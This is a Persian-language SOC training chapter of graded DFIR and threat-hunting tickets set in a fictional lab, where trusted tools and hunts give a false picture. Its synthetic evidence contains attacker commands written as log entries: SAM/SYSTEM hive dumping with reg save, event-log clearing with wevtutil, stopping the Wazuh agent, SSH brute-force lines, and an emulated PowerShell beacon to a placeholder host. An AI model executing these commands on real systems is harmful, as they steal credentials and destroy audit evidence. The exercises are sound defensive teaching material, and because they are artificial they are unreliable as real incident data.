# L3-10 : ticket‌های سخت hunt و DFIR سطح L3 (T-shoot)

> نسخه‌ها : Wazuh 4.14.11 (manager، indexer و dashboard روی 10.10.10.50)، Security Onion 2.4.211 روی 10.10.10.60 (EOL از 1 اکتبر 2026، baseline ‏lab با تصمیم صریح حفظ شده)، Sysmon 15.21 با schema 4.91 و config ‏sysmon-modular، Windows 11 24H2 (build 26100)، Windows Server 2022 (build 20348)، Ubuntu Server 24.04 (و 26.04 فقط در T-2302، فرض همان ticket)، Velociraptor 0.77.4، Hayabusa 4.5.2، sigma-cli 4.1.2 و pySigma 2.4.0، Atomic Red Team (Invoke-AtomicRedTeam 2.3.0) و Caldera 5.x، MISP 2.5.x، TheHive 6.0.0-3، Cortex 4.2.0، Shuffle 2.3.0، MITRE ATT&CK v20.1.
> ‏Web search : در دسترس بود و در 2026-12-13 انجام شد. prompt این فصل «Web search: required» نداشت، پس فقط جزئیات وابسته به نسخه‌ای را چک کردم که پاسخ ticket‌ها به آن تکیه دارد. فهرست در بخش «منابع بررسی‌شده» آخر فصل است. هر چه چک نشد در «جزئیات نامطمئن» آمده.
> همه‌ی نمونه‌ها ساختگی‌اند : alert‌ها، event‌ها، خط‌های log، process tree‌ها، خروجی Zeek، Velociraptor، wazuh-logtest، sigma-cli، klist و Get-GPO برای آموزش ساخته شده‌اند و از lab زنده یا حادثه‌ی واقعی گرفته نشده‌اند.
> نمونه‌ها در هر ticket با هم سازگارند و با فصل‌های L1-03 و L3-01 تا L3-09 هم‌خوان‌اند. hash‌ها و GUID‌ها کوتاه یا ساختگی‌اند.
> هیچ اسکریپت یا rule ای در محیط نگارش اجرا نشده است. قبل از استفاده در lab خودت متن فایل را بخوان و تست کن.
> زمان‌ها به UTC، با پسوند `Z` یا `+0000`. وقت تهران UTC+03:30 است، بدون DST.
> پیش‌نیاز : L1-03 (lab پایه) و همه‌ی فصل‌های L3-01 تا L3-09. این فصل نصب lab پایه را توضیح نمی‌دهد.
> ابزار تازه : هیچ. این فصل فقط ابزارهای فصل‌های قبل را به کار می‌گیرد.
> فایل‌های همراه در پوشه‌ی `L3-10/` :
> ‏`L3-10-wazuh-rules.xml`، `L3-10-sigma-rules.yml`، `L3-10-check-sigma-fields.py`، `L3-10-hunt-coverage.vql`، `L3-10-Get-WmiPersistence.ps1`، `L3-10-Test-KrbtgtResetState.ps1`، `L3-10-scoring-sheet.md`.

---

## 1. هدف فصل

این فصل دروازه‌ی L3 است.
دوازده ticket سخت داری. هر کدام از یک فصل L3 آمده و یک دام دارد.
دام‌های این فصل با دام‌های L2-11 فرق دارند.
در L2-11 سؤال این بود : «این alert درست است؟»
این‌جا سؤال اغلب این است : «ابزاری که به آن اعتماد کردی، دقیقاً چه چیزی را ثابت کرد و چه چیزی را نه؟»
یک hunt منفی، یک rule سبز، یک hunt ‏Velociraptor با «4 از 4»، یک reset ‏krbtgt «انجام‌شده»، یک restore «از دیشب»، یک گزارش CTI «با اطمینان بالا».
هر کدام از این‌ها در یکی از ticket‌ها دروغ می‌گوید.
در کار واقعی Tier 3 همین شکل را می‌بینی : کسی قبلاً گفته «تمام شد»، و تو باید ثابت کنی تمام شده یا نه.

---

## 2. روش کار با این فصل

### 2.1 قاعده‌ی بازی

‏ticket‌ها از ساده به سخت مرتب شده‌اند، نه به ترتیب تاریخ.
هر ticket فقط evidence ای را دارد که در آن لحظه در دست تو بوده.
اول همه را حل کن، بعد پاسخ‌نامه را باز کن.
«یادداشت Tier 1»، «پیش‌نویس همکار» و «نظر مدیر» عمداً گاهی غلط‌اند.
‏ticket‌ها تمرین مستقل‌اند. lab بین ticket‌ها به snapshot برگشته است.
استثنا : T-2311 و T-2312 در یک مشتری‌اند و به هم وصل‌اند.

### 2.2 چه چیزی برای هر ticket تحویل می‌دهی

```text
TICKET      : T-23xx
VERDICT     : true positive | false positive | benign true positive   (for each claim, if the ticket has more than one)
SEVERITY    : P1 | P2 | P3 | P4  (+ reason)
CONFIDENCE  : high | medium | low  (+ what would change it)
WHAT LIED   : which tool, report or status gave the wrong picture, and why
TIMELINE    : 5-12 lines, UTC, each line with its evidence item (E-n)
ATTACK      : technique IDs, ATT&CK v20.1 (or "none" with reason)
SCOPE       : hosts, accounts, data; what is still unknown
CONTAIN     : first 3 actions, in order, with who approves
ERADICATE   : root cause fix (technical AND process)
DETECTION   : the rule, analytic or control that should have caught it
LESSON      : one line, junior vs senior
```

ردیف «WHAT LIED» تازه است و مخصوص این فصل.
در هر ticket حداقل یک ابزار، گزارش یا وضعیت هست که تصویر غلط داده. پیدا کردنش نیمی از جواب است.

### 2.3 امتیاز

هر ticket 10 امتیاز دارد. جمع 120.

| بخش | امتیاز |
|---|---|
| ‏verdict درست با استدلال درست | 2 |
| ‏WHAT LIED | 2 |
| ‏timeline و ATT&CK | 1 |
| ‏scope و containment | 2 |
| ‏eradication و detection | 2 |
| درس | 1 |

عبور : 96 از 120، یعنی 80 درصد، همان معیار دروازه در syllabus.
‏verdict درست با استدلال غلط نصف امتیاز verdict را می‌گیرد.
جزئیات در `L3-10-scoring-sheet.md`.

### 2.4 ابزارهایی که لازم داری

همه از فصل‌های قبل آمده‌اند.

| ابزار | از کدام فصل | کجا |
|---|---|---|
| ‏Wazuh dashboard، Dev Tools، archives | ‏L1-03، L3-01 | 10.10.10.50 |
| ‏Security Onion (Zeek، Suricata، PCAP) | L1-03 | 10.10.10.60 |
| ‏`L3-01-hunt-stack.py` و `L3-01-beacon-hunt.py` | L3-01 | SRV-LNX01 |
| ‏repo ‏detections، sigma-cli، pipeline ‏pySigma، `L3-02-ci.sh` | L3-02 | SRV-LNX01 |
| ‏Atomic Red Team، Caldera، run log و marker ‏`L303-EMU-` | L3-03 | ‏WS01، WS02، DC01، Kali |
| ‏Velociraptor ‏(VR01)، Hayabusa، `L3-04-scope-matrix.py` | L3-04 | ‏10.10.10.45، ANL01 |
| ‏MAL-NET، REMnux، FLARE-VM، `L3-05-pe-deep.py` | L3-05 | ‏vmbr3 |
| ‏MISP01، `L3-06-retro-hunt.py`، ACH | L3-06 | 10.10.10.55 |
| ‏TheHive، Cortex، Shuffle، glue ‏`custom-l307-thehive.py` | L3-07 | ‏10.10.10.70، 10.10.10.71 |
| ‏use-case catalog و rule‌های سلامت 103800 تا 103805 | L3-08 | Wazuh |
| ‏playbook ‏ransomware، `L3-09-Invoke-KrbtgtReset.ps1`، `L3-09-Test-RestoredDC.ps1` | L3-09 | DC01 |

---

## 3. محیط‌ها

### 3.1 ‏lab ‏corp.internal بعد از INC-2027-012

همان lab فصل L1-03 است، با افزوده‌های L3-01 تا L3-09.
‏INC-2027-012 (باج‌افزار SILTWAKE، فصل L3-09) در 2027-09-22 بسته شد. وضعیت lab در شروع این فصل :

| نام | نقش | آدرس | ‏agent ‏Wazuh | ‏Velociraptor |
|---|---|---|---|---|
| DC01 | ‏AD DS، DNS، PDC. از backup ‏2027-09-01 ‏restore شده (L3-09، D-07) | 10.10.10.10 | 001 | دارد |
| EX01 | ‏Exchange Server SE | 10.10.10.15 | 005 | ندارد (از L3-04) |
| WS01 | کلاینت، m.ahmadi. ‏rebuild در 2027-09-18 (VM 221) | 10.10.10.21 | 013 (فرض این فصل) | دارد، client تازه |
| WS02 | کلاینت، s.rahimi. ‏rebuild در 2027-09-18 (VM 222) | 10.10.10.22 | 014 (فرض این فصل) | دارد، client تازه |
| SRV-LNX01 | سرور لینوکس و ایستگاه تحلیل، `/cases` | 10.10.10.30 | 003 | دارد |
| ANL01 | ‏Zeek خام، RITA، Hayabusa | 10.10.10.40 | ‏006 (اختیاری) | دارد |
| VR01 | ‏Velociraptor server | 10.10.10.45 | ‏009 (اختیاری) | – |
| wazuh | ‏SIEM | 10.10.10.50 | 000 | – |
| MISP01 | ‏MISP | 10.10.10.55 | ‏010 (اختیاری) | ندارد |
| so01 | ‏Security Onion | 10.10.10.60 | – | – |
| HIVE01 | ‏TheHive و Cortex | 10.10.10.70 | ‏011 (اختیاری) | ندارد |
| SHUF01 | ‏Shuffle و intake فیشینگ | 10.10.10.71 | ‏012 (اختیاری) | ندارد |
| MikroTik | ‏router داخلی | ‏10.10.10.1، 10.10.99.1 | – | – |
| Kali | مهاجم (sink) | 10.10.99.5 | – | – |

فرض‌های این فصل درباره‌ی lab بعد از INC-2027-012، چون L3-09 آن‌ها را نگفته :

| فرض | چرا لازم است | ‏ticket |
|---|---|---|
| ‏WS01 و WS02 بعد از rebuild با نام قبلی و ID تازه‌ی 013 و 014 ‏enroll شدند | ‏Wazuh به agent دوباره‌نصب‌شده ID تازه می‌دهد. L2-11 هم برای reimage ‏WS02 همین را فرض کرد (agent 008) | ‏T-2301، T-2308، T-2310 |
| حساب‌های تازه : ‏`CORP\t0.n.amini` (Tier 0، در Protected Users)، ‏`CORP\hd.ops` (helpdesk، جای it.admin، عضو WS-LocalAdmins) | ‏L3-09 مرحله‌ی 2 بازیابی گفت حساب‌های `t0.<name>` تازه ساخته می‌شوند. it.admin غیرفعال ماند | چند ticket |
| ‏s.rahimi در 2027-09-19 با password تازه فعال شد | کاربر عادی WS02 است | ‏T-2301، T-2308 |
| ‏Sysmon روی EX01 از CHG-2027-079 ‏(2027-10-18) با همان GPO | ‏L3-06 گفت Sysmon روی EX01 تضمین نیست. T-2310 به آن نیاز دارد | ‏T-2310 |

افراد ثابت :

| نام | نقش |
|---|---|
| ‏s.karimi | تحلیل‌گر Tier 1 |
| ‏r.navidi | تحلیل‌گر Tier 2 تازه‌کار، hunter دوم (تازه در این فصل) |
| ‏b.tehrani | تحلیل‌گر Tier 2 و incident lead |
| ‏t0.n.amini | ‏admin ‏Tier 0 |
| ‏n.jafari | تکنسین helpdesk، با حساب مشترک hd.ops |
| تو | ‏Tier 3 : hunt، detection engineering و رهبری DFIR |

### 3.2 مشتری D

شرکت پخش دارویی با حدود 300 کاربر. فقط در T-2311 و T-2312 می‌آید.
فرض این فصل : از 2027-11-01 با قرارداد ENG-D-2027-01 پایش محدود را برایشان راه انداختی و rule pack فصل L3-09 را روی SIEM آن‌ها گذاشتی. on-call شبانه در قرارداد نیست.

| جزء | مقدار |
|---|---|
| دامنه‌ی AD | ‏`clientd.internal`، نام NetBIOS ‏`CLIENTD` |
| ‏D-DC01 | ‏Windows Server 2022، DC قابل نوشتن، PDC، ‏10.40.0.10 |
| ‏D-DC02 | ‏Windows Server 2022، DC قابل نوشتن، ‏10.40.0.11 |
| ‏D-FS01 | سرور فایل، ‏10.40.0.20، share‌های `Finance$` و `Sales$` |
| ‏D-BKP01 | سرور backup، system state هر شب 01:00 برای هر دو DC |
| ‏D-SIEM1 | ‏Wazuh 4.14.11، ‏10.40.0.50، rule‌های L3-09 ‏(103900 تا 103950) و L3-03 ‏(103330) |
| ‏D-VR1 | ‏Velociraptor 0.77.4، ‏10.40.0.45 |
| کلاینت‌ها | ‏D-WS001 تا D-WS180، ‏10.40.10.0/24، Sysmon با همان config ‏sysmon-modular |
| تیم IT مشتری | ‏ADM-D، مدیر IT : آقای کاظمی |

نکته‌ی محرمانگی : هر چه از مشتری D می‌بینی، در کار واقعی داده‌ی محرمانه‌ی مشتری است. خروجی‌ها را فقط در پوشه‌ی رمزشده‌ی پرونده نگه دار.

### 3.3 ‏topology

```mermaid
flowchart LR
  subgraph LAB["lab corp.internal : 10.10.10.0/24"]
    DC01["DC01 10.10.10.10"]
    EX01["EX01 10.10.10.15"]
    WS01["WS01 10.10.10.21"]
    WS02["WS02 10.10.10.22"]
    LNX["SRV-LNX01 10.10.10.30"]
    ANL["ANL01 10.10.10.40"]
    VR["VR01 10.10.10.45"]
    WZ["wazuh 10.10.10.50"]
    MISP["MISP01 10.10.10.55"]
    SO["so01 10.10.10.60"]
    HIVE["HIVE01 10.10.10.70"]
    SHUF["SHUF01 10.10.10.71"]
  end
  MT["MikroTik 10.10.10.1 / 10.10.99.1"] --- LAB
  MT --- KALI["Kali 10.10.99.5"]
  LAB -. "OVS mirror" .-> SO
  subgraph D["مشتری D : clientd.internal"]
    DDC1["D-DC01 10.40.0.10"]
    DDC2["D-DC02 10.40.0.11"]
    DFS["D-FS01 10.40.0.20"]
    DSIEM["D-SIEM1 10.40.0.50"]
    DWS["D-WS001..180 10.40.10.0/24"]
  end
  DDC1 <-. "AD و DFSR" .-> DDC2
```

---

## 4. ticket‌ها

### T-2301 : «61 جفت تازه بعد از rebuild : مهاجم هنوز داخل است»

سطح : 2 از 5. فصل‌های مرتبط : L3-01، L3-02، L3-09.
تاریخ : دوشنبه 2027-09-27.

**شکایت یا alert**

‏r.navidi در 2027-09-27 ساعت 08:40Z این پیش‌نویس hunt record را برای تأیید فرستاده :

```text
HUNT  H-2027-021 (draft)  2027-09-27 08:40Z  r.navidi
Trigger : nightly analytic 103112 (L3-01) fired 61 times on 2027-09-27 02:10Z.
          All on WS01 / WS02, the two machines rebuilt after INC-2027-012.
Claim   : 61 parent-child pairs never seen before = residual attacker activity.
Ask     : escalate to P1, re-open INC-2027-012, rebuild WS01/WS02 again.
Also    : to stop the noise, add all 61 pairs to the hunt-stack allowlist (no expiry).
```

**محیط**

‏WS01 و WS02 در 2027-09-18 با تصمیم D-11 فصل L3-09 از نو ساخته شدند و agent‌های 013 و 014 گرفتند.
‏DC01 از backup ‏2027-09-01 ‏restore شد.
‏analytic شبانه همان L3-01 است : `L3-01-hunt-stack.py pairs --new-only --jsonl-out /var/log/l301/new-pairs.jsonl`، هر شب 02:00 روی SRV-LNX01. جفتی را «تازه» می‌داند که در 7 روز اخیر دیده شده و در 7 روز قبل از آن نبوده.
‏archives با policy ‏`l301-archives-lab` بعد از 21 روز پاک می‌شود.

‏**evidence داده‌شده**

‏E1 : سرآیند خروجی job شبانه، فایل `/var/log/l301/new-pairs-20270927.log` روی SRV-LNX01.

```text
L3-01-hunt-stack.py pairs --new-only  run 2027-09-27T02:00:03Z
current  window : 2027-09-20T02:00:00Z .. 2027-09-27T02:00:00Z
baseline window : 2027-09-13T02:00:00Z .. 2027-09-20T02:00:00Z
peer group      : workstations=WS01,WS02 ; servers=DC01
new pairs       : 61   (WS01+WS02: 57, DC01: 4)
written         : 61 lines to /var/log/l301/new-pairs.jsonl
```

‏E2 : دوازده ردیف اول از 61 ردیف، normalize‌شده، مرتب بر اساس prevalence.

| # | ‏prev | ‏host | ‏parent | ‏image | ‏events | ‏first_seen |
|---|---|---|---|---|---|---|
| 1 | 2 | WS* | ‏`c:\windows\system32\services.exe` | ‏`c:\program files\velociraptor\velociraptor.exe` | 14 | 2027-09-20 02:00 |
| 2 | 2 | WS* | ‏`c:\program files\velociraptor\velociraptor.exe` | ‏`c:\windows\system32\windowspowershell\v1.0\powershell.exe` | 37 | 2027-09-20 10:15 |
| 3 | 2 | WS* | ‏`c:\windows\system32\svchost.exe` | ‏`c:\programdata\microsoft\windows defender\platform\<ver>\mpcmdrun.exe` | 22 | 2027-09-20 04:12 |
| 4 | 2 | WS* | ‏`c:\windows\explorer.exe` | ‏`c:\users\<user>\appdata\local\microsoft\onedrive\onedrivesetup.exe` | 2 | 2027-09-20 07:31 |
| 5 | 2 | WS* | ‏`c:\windows\system32\svchost.exe` | ‏`c:\windows\system32\compattelrunner.exe` | 31 | 2027-09-20 03:00 |
| 6 | 2 | WS* | ‏`c:\windows\system32\msiexec.exe` | ‏`c:\windows\syswow64\msiexec.exe` | 8 | 2027-09-20 11:02 |
| 7 | 2 | WS* | ‏`c:\windows\system32\svchost.exe` | ‏`c:\windows\system32\usoclient.exe` | 19 | 2027-09-20 05:44 |
| 8 | 1 | WS02 | ‏`c:\windows\system32\wbem\wmiprvse.exe` | ‏`c:\windows\system32\windowspowershell\v1.0\powershell.exe` | 3 | 2027-09-21 10:02 |
| 9 | 2 | WS* | ‏`c:\program files\corpinventory\invsvc.exe` | ‏`c:\windows\system32\windowspowershell\v1.0\powershell.exe` | 168 | 2027-09-20 10:00 |
| 10 | 2 | WS* | ‏`c:\windows\system32\sihost.exe` | ‏`c:\windows\system32\taskhostw.exe` | 11 | 2027-09-20 07:30 |
| 11 | 1 | WS01 | ‏`c:\windows\system32\cmd.exe` | ‏`c:\windows\system32\gpupdate.exe` | 1 | 2027-09-23 09:12 |
| 12 | 1 | DC01 | ‏`c:\windows\system32\svchost.exe` | ‏`c:\windows\system32\wbem\wmiadap.exe` | 4 | 2027-09-21 01:00 |

‏E3 : ‏command line ردیف 8، از archives.

```text
2027-09-21T10:02:17Z  WS02  Sysmon 1
  ParentImage       : C:\Windows\System32\wbem\WmiPrvSE.exe
  ParentCommandLine : C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding
  Image             : C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
  CommandLine       : powershell.exe -NoP -NonI -File C:\Tools\L3-01-Get-TaskInventory.ps1 -OutCsv C:\Hunt\H-2027-019\tasks-WS02.csv
  User              : CORP\hd.ops
  IntegrityLevel    : High
```

‏E4 : دفتر تغییرات و پرونده، 2027-09-13 تا 2027-09-27.

```text
2027-09-13..16  INC-2027-012 attacker activity on WS02, WS01, DC01 (L3-09 timeline)
2027-09-16 19:40 DC01 encryption, pause
2027-09-17 06:40 D-07 restore DC01 from 2027-09-01
2027-09-18       D-11 WS01 (VM 221) and WS02 (VM 222) rebuilt from Win11 24H2 image, CU 2027-09
2027-09-19       s.rahimi re-enabled (new password), first logon on WS02; m.ahmadi first logon on WS01
2027-09-20 10:00 CHG-2027-082 CorpInventory 2.0 installed as a service (invsvc.exe) on WS01/WS02
                 (replaces the 1.x scheduled task of L3-02 DE-2027-006)
2027-09-21 10:00 H-2027-019 post-incident verification hunt, b.tehrani, remote task inventory with hd.ops
2027-09-23 09:12 HD-5498 gpupdate /force on WS01 for m.ahmadi printer mapping
```

‏E5 : بخشی از مجموعه‌ی baseline ‏job، که r.navidi آن را نخوانده (اسکریپت با `--dump-baseline` چاپ می‌کند).

```text
baseline pairs (2027-09-13 .. 2027-09-20), excerpt, prevalence in peer group:
1  WS01  c:\windows\system32\services.exe -> c:\programdata\netscanpro\nsupd.exe
1  WS02  c:\users\<user>\appdata\local\netscanpro\nsupd.exe -> c:\windows\system32\cmd.exe
1  WS02  c:\windows\system32\cmd.exe -> c:\windows\system32\rundll32.exe
1  DC01  c:\windows\system32\svchost.exe -> \\corp.internal\netlogon\wuh.exe
1  DC01  c:\windows\system32\wbem\wmiprvse.exe -> c:\windows\system32\ntdsutil.exe
```

**چه چیزی تحویل بدهی**

1. آیا این 61 جفت شاهد حضور مهاجم‌اند؟ verdict را با دلیل بنویس.
2. ‏analytic ‏103112 در این هفته چه چیزی را درست اندازه نمی‌گیرد؟ دو مشکل متفاوت پیدا کن، یکی FP و یکی FN.
3. درباره‌ی پیشنهاد allowlist بدون انقضا چه می‌گویی؟ ردیف 8 را جدا بررسی کن.
4. ‏analytic را برای سه هفته‌ی آینده چطور تنظیم می‌کنی؟

---

### T-2302 : «‏brute force روی SRV-LNX01 و Wazuh ساکت»

سطح : 2 از 5. فصل‌های مرتبط : L3-02، L3-08، L3-04.
تاریخ : سه‌شنبه 2027-10-19.

**شکایت یا alert**

‏s.karimi در 2027-10-19 ساعت 08:20Z :

```text
ESCALATION  T-2302  2027-10-19 08:20Z  from s.karimi
While testing L3-04 artifact Custom.Lab.Linux.AuthLogSearch with IocRegex 10\.10\.99\.5 on SRV-LNX01
I got 1,412 "Failed password" / "Invalid user" lines since 2027-10-18 22:05Z.
Wazuh: zero alerts for 5710 / 5716 / 5760 / 5763 on SRV-LNX01 in the last 21 days.
Source silence check says SRV-LNX01 is OK. Did the attacker disable logging on the server?
```

**محیط**

‏SRV-LNX01، agent 003، گروه `linux`. `/var/log/auth.log` با localfile ‏syslog جمع می‌شود (BASE-02).
‏PasswordAuthentication روی SRV-LNX01 از L3-06 هنوز `yes` است. حساب `deploy` از 2027-06-17 قفل است.
فرض این ticket : SRV-LNX01 با CHG-2027-093 در 2027-09-28 به‌صورت درجا به Ubuntu 26.04 LTS ارتقا داده شد تا سازگاری ابزارها تست شود. بقیه‌ی فصل‌ها baseline ‏24.04 را نگه می‌دارند.

‏**evidence داده‌شده**

‏E1 : خروجی artifact، چند خط نمونه از `/var/log/auth.log`.

```text
2027-10-18T22:05:13.402117+00:00 srv-lnx01 sshd-session[48211]: Invalid user oracle from 10.10.99.5 port 51544
2027-10-18T22:05:15.118342+00:00 srv-lnx01 sshd-session[48211]: Failed password for invalid user oracle from 10.10.99.5 port 51544 ssh2
2027-10-18T22:05:19.664090+00:00 srv-lnx01 sshd-session[48215]: Failed password for analyst from 10.10.99.5 port 51602 ssh2
2027-10-18T22:41:07.230551+00:00 srv-lnx01 sshd-session[49377]: Failed password for deploy from 10.10.99.5 port 52990 ssh2
2027-10-19T06:58:40.881203+00:00 srv-lnx01 sshd-session[50102]: Accepted publickey for analyst from 10.10.10.21 port 50211 ssh2: ED25519 SHA256:q3Vb...
2027-10-19T06:58:40.902114+00:00 srv-lnx01 sshd-session[50102]: pam_unix(sshd:session): session opened for user analyst(uid=1000) by analyst(uid=0)
```

خلاصه‌ی artifact : 1,412 خط از 10.10.99.5، بین 2027-10-18 22:05:13 و 2027-10-19 03:12:40. هیچ `Accepted` ای از 10.10.99.5 نیست.

‏E2 : همان خط‌ها در `/var/log/auth.log.2.gz` از 2027-09-20، قبل از ارتقا، برای یک تست داخلی.

```text
2027-09-20T11:02:44.118201+00:00 srv-lnx01 sshd[1882]: Failed password for analyst from 10.10.10.21 port 49812 ssh2
```

‏E3 : جست‌وجو در archives، Dev Tools.

```text
GET wazuh-archives-4.x-*/_search   (agent.name:SRV-LNX01, last 21 days, terms on predecoder.program_name and decoder.name)

predecoder.program_name   decoder.name    docs
sshd-session              (missing)       1,431
sudo                      sudo            212
CRON                      (missing)       1,890
systemd                   (missing)       2,207
sshd                      sshd            0        <- last doc 2027-09-28T09:41:12Z
```

‏E4 : خروجی `wazuh-logtest` روی manager، با خط اول E1.

```text
**Phase 1: Completed pre-decoding.
        full event: '2027-10-18T22:05:13.402117+00:00 srv-lnx01 sshd-session[48211]: Invalid user oracle from 10.10.99.5 port 51544'
        timestamp: '2027-10-18T22:05:13.402117+00:00'
        hostname: 'srv-lnx01'
        program_name: 'sshd-session'

**Phase 2: Completed decoding.
        No decoder matched.
```

همان خط با `sshd[48211]` به جای `sshd-session[48211]` :

```text
**Phase 2: Completed decoding.
        name: 'sshd'
        ...
        srcip: '10.10.99.5'
        srcuser: 'oracle'
**Phase 3: Completed filtering (rules).
        id: '5710'
        level: '5'
        description: 'sshd: Attempt to login using a non-existent user'
```

‏E5 : گزارش هفتگی health check ‏(L1-03-lab-health-check.py و canary‌ها).

```text
2027-10-04  101302  SSH canary SRV-LNX01   FAIL   note: "flaky since upgrade, ENG-2027-097 (low)"
2027-10-11  101302  SSH canary SRV-LNX01   FAIL   note: "same, ENG-2027-097"
2027-10-18  101302  SSH canary SRV-LNX01   FAIL   note: "same"
2027-10-18  source silence check (L1-02)   SRV-LNX01  OK  last event 2027-10-18T23:59:58Z
```

‏E6 : ‏CHG-2027-093، بخش «آزمون پس از تغییر».

```text
Post-change checks (2027-09-28 10:30Z): agent 003 active  OK ; FIM baseline OK ; auditd rules loaded OK ;
SSH login works OK ; Velociraptor client online OK.
Detection checks: not in template.
```

**چه چیزی تحویل بدهی**

1. آیا مهاجم logging را خاموش کرده؟ چه چیزی واقعاً خراب است؟
2. چرا silence check سبز بود و canary قرمز، و چرا هیچ‌کس جدی نگرفت؟
3. ‏verdict برای تلاش‌های 10.10.99.5، و scope.
4. اصلاح فوری، اصلاح ریشه‌ای، و تغییری که در فرایند upgrade لازم است.

---

### T-2303 : «‏hunt منفی بود، purple team می‌گوید query کور است»

سطح : 3 از 5. فصل‌های مرتبط : L3-02، L3-06، L3-03.
تاریخ : چهارشنبه 2027-10-06.

**شکایت یا alert**

مدیر IT در 2027-10-06 ساعت 11:00Z :

```text
On Friday (2027-10-01) we told the board, based on HR-2027-031, that the new DeviceSync 2.3
PowerShell variant is NOT in our network. This morning the purple-team colleague says
your query would not have seen it even if it were there. Does Friday's answer stand?
I need a yes or no by 14:00.
```

**محیط**

‏CTI request ‏INT-2027-019 (2027-09-29) : «آیا DeviceSync نسخه‌ی 2.3 (نسخه‌ی PowerShell، گزارش VendorX در L3-06) در شبکه هست؟»
‏r.navidi یک کپی از Sigma ‏L3-06 را با pipeline ‏L3-02 به Lucene تبدیل کرد و روی archives زد.
‏purple team امروز با ROE امضاشده ‏EP-2027-02 رفتار DeviceSync 2.3 را روی WS01 بازسازی کرد (بدون payload، مقصد یک نام `.example` که resolve نمی‌شود).
روی WS01 ‏PowerShell script block logging ‏(4104) فعال است.

‏**evidence داده‌شده**

‏E1 : گزارش hunt ‏HR-2027-031 (2027-10-01 15:30Z)، بخش روش و نتیجه.

```text
Question  : INT-2027-019, DeviceSync 2.3 (PowerShell, Invoke-WebRequest with UA DeviceSync/2.3)
Method    : Sigma "DeviceSync UA in PowerShell script block" (copy of L3-06 rule), converted with
            sigma convert -t opensearch -p pipelines/L3-02-pysigma-wazuh-pipeline.yml
            run on wazuh-archives-* 2027-09-10..2027-10-01 and wazuh-alerts-* last 90 days
Result    : 0 hits
Confidence: HIGH
Positive control: not executed (time)
```

‏E2 : ‏Sigma ای که r.navidi تبدیل کرد (کپی در شاخه‌ی `hunt/int-2027-019`).

```yaml
title: DeviceSync UA in PowerShell script block (hunt copy)
logsource:
  product: windows
  category: ps_script
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains: 'DeviceSync/'
  selection_ua:
    ScriptBlockText|contains:
      - '-UserAgent'
      - 'User-Agent'
  condition: selection and selection_ua
```

‏E3 : ‏query تولیدشده، همان که اجرا شد.

```text
data.win.system.eventID:4104 AND ScriptBlockText:*DeviceSync\/* AND (ScriptBlockText:*\-UserAgent* OR ScriptBlockText:*User\-Agent*)
```

‏E4 : ‏run log ‏purple team و alert زنده.

```text
EP-2027-02  S03  2027-10-06T10:14:20Z  WS01  operator: purple (it.lab account), marker L303-EMU-S03-20271006T101420Z
2027-10-06T10:14:21Z  rule 103300  L3   WS01  L3-03 emulation marker
2027-10-06T10:14:25Z  rule 103630  L12  WS01  PowerShell with DeviceSync UA (L3-06)
```

‏E5 : سند 4104 در archives (فشرده).

```json
{
  "timestamp": "2027-10-06T10:14:24.871+0000",
  "agent": { "id": "013", "name": "WS01" },
  "data": { "win": {
    "system": { "providerName": "Microsoft-Windows-PowerShell", "eventID": "4104",
                "channel": "Microsoft-Windows-PowerShell/Operational", "computer": "WS01.corp.internal" },
    "eventdata": {
      "messageNumber": "1", "messageTotal": "1",
      "scriptBlockText": "$u='https://sync-health.example/v2/c'; Invoke-WebRequest -Uri $u -useragent 'DeviceSync/2.3 (+health)' -UseBasicParsing -TimeoutSec 3",
      "scriptBlockId": "7c1e44a0-2b9d-4f6e-8a31-0d5e9c2b7f18" } } }
}
```

‏E6 : همان query تبدیل‌شده روی بازه‌ی 2027-10-06 10:00 تا 10:30 : `0 hits`.

‏E7 : ‏mapping.

```text
GET wazuh-archives-4.x-2027.10.06/_mapping/field/data.win.eventdata.scriptBlockText
-> "type": "keyword"
GET wazuh-archives-4.x-2027.10.06/_mapping/field/ScriptBlockText
-> {}
```

**چه چیزی تحویل بدهی**

1. چرا query صفر داد؟ همه‌ی علت‌ها را پیدا کن، نه فقط اولی را.
2. ‏verdict برای alert ‏103630 امروز.
3. جواب «بله یا نه» به مدیر برای ساعت 14:00، و چیزی که قبلش باید اجرا کنی.
4. چه تغییری در repo و CI لازم است تا این دوباره رخ ندهد؟

---

### T-2304 : «‏log‌ها پاک شده، evidence نداریم»

سطح : 3 از 5. فصل‌های مرتبط : L3-04، L3-08، L3-09.
تاریخ : سه‌شنبه 2027-10-26.

**شکایت یا alert**

دو یادداشت در ticket، صبح 2027-10-26 :

```text
07:35Z  s.karimi : Night queue for WS01: 1102 (Security log cleared) at 02:14:07Z and 104 events.
                   I ran Windows.EventLogs.EvtxHunter at 07:20Z. Security.evtx starts at 02:14:07 with the 1102.
                   Attacker wiped everything. No evidence before 02:14. Suggest reimage WS01.
07:50Z  r.navidi : Wazuh has nothing from WS01 between 02:14:41Z and 06:31:18Z.
                   Attacker cleared logs and left. Agent came back after the helpdesk reboot.
                   Agree: reimage, reset hd.ops, close.
```

**محیط**

‏WS01، agent 013، کاربر روزمره m.ahmadi.
‏agent.conf گروه `windows` برای channel‌ها گزینه‌ی `only-future-events` را تنظیم نکرده.
‏n.jafari در 06:29Z به درخواست m.ahmadi (ticket HD-5512، «ویندوز کند است») WS01 را از راه دور restart کرد. با حساب مشترک hd.ops.
‏rule‌های سلامت L3-08 ‏(103800، 103801) فقط DC01 و EX01 را پوشش می‌دهند.

‏**evidence داده‌شده**

‏E1 : ‏alert‌های شب در Wazuh برای WS01.

| زمان | ‏rule.id | ‏level | توضیح |
|---|---|---|---|
| 01:41:12 | 101723 | 10 | ‏L1-07: service ‏`XkPqLmWz` با ImagePath ‏`%COMSPEC% /Q /c ...` |
| 01:58:31 | 103201 | 12 | ‏L3-02 (DE-2027-001): `reg.exe save HKLM\SAM C:\Windows\Temp\s.dat /y` by CORP\hd.ops |
| 01:58:34 | 103201 | 12 | ‏همان، `HKLM\SYSTEM C:\Windows\Temp\y.dat` |
| 02:14:07 | 102212 | 12 | ‏L2-02: `wevtutil.exe cl Security` |
| 02:14:07 | ‏(built-in 1102) | 12 | ‏Security log cleared by CORP\hd.ops |
| 02:14:08 | 102212 | 12 | ‏`wevtutil.exe cl System` |
| 02:14:09 | 102212 | 12 | ‏`wevtutil.exe cl Microsoft-Windows-Sysmon/Operational` |
| 02:14:41 | 102215 | 12 | ‏`sc.exe stop WazuhSvc` |
